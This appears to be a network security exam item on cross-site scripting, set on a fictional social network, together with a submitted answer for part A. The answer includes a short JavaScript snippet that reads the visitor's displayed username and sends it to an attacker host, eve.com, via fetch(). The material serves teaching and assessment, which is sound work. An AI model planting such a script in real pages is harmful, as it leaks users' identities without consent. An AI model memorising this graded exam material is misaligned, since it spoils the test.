# Earlier parts of this exam question

This question has earlier parts, already answered. The parts below were judged relevant to the part you are answering now. Each gives that part's question and the answer that was submitted for it. The problem setup they establish applies to your part too. Earlier parts not shown were judged irrelevant; do not assume they did not exist.

## Earlier part 1

You are taking a written university "Network Security" exam.

# Topic: Cross Site Scripting (XSS) (7 points)

## Problem context

friendly.com is a social network website with the following properties:
- A user cannot know who visited his profile.
- When a user logs in, his username is displayed for him at the corner of the page.
- The logout button leads to friendly.com/logout which logs the user out.

Eve, a malicious and curious user, discovered that she can include HTML content in the *about me* section of her profile page that is displayed to users who view her profile.

## Question A: Privacy Violation (2 points)

How can Eve discover the usernames of the users visiting her profile?

## How to submit

Write your complete answer to `/app/answers/A.md` in Markdown (LaTeX or Unicode math is fine). Give rigorous reasoning for each claim, as in a written exam. Only this file is graded.


### Answer submitted for part 1

# Answer to Question A: Privacy Violation

Eve can exploit the Cross-Site Scripting (XSS) vulnerability in the *about me* section of her profile to discover the usernames of users visiting her profile. Here's how she can do it:

1. **Inject Malicious Script**: Eve can include a malicious script in her *about me* section that sends a request to a server she controls whenever her profile is viewed. This script can extract the username displayed in the corner of the page.

2. **Extract Username**: The script can use JavaScript to access the DOM (Document Object Model) and extract the username from the HTML element where it is displayed.

3. **Send Data to Eve's Server**: The script can send the extracted username to a server controlled by Eve. This can be done using an AJAX request or by loading an image from Eve's server with the username as a query parameter.

Here is an example of what the malicious script might look like:

```html
<script>
  // Extract the username from the DOM
  const username = document.querySelector('.username').textContent;
  
  // Send the username to Eve's server
  fetch('http://eve.com/steal?username=' + encodeURIComponent(username))
    .then(response => response.text())
    .then(data => console.log(data))
    .catch(error => console.error('Error:', error));
</script>
```

When a user visits Eve's profile, this script will execute, sending the user's username to Eve's server. Eve can then collect and analyze this data to discover the usernames of users visiting her profile.
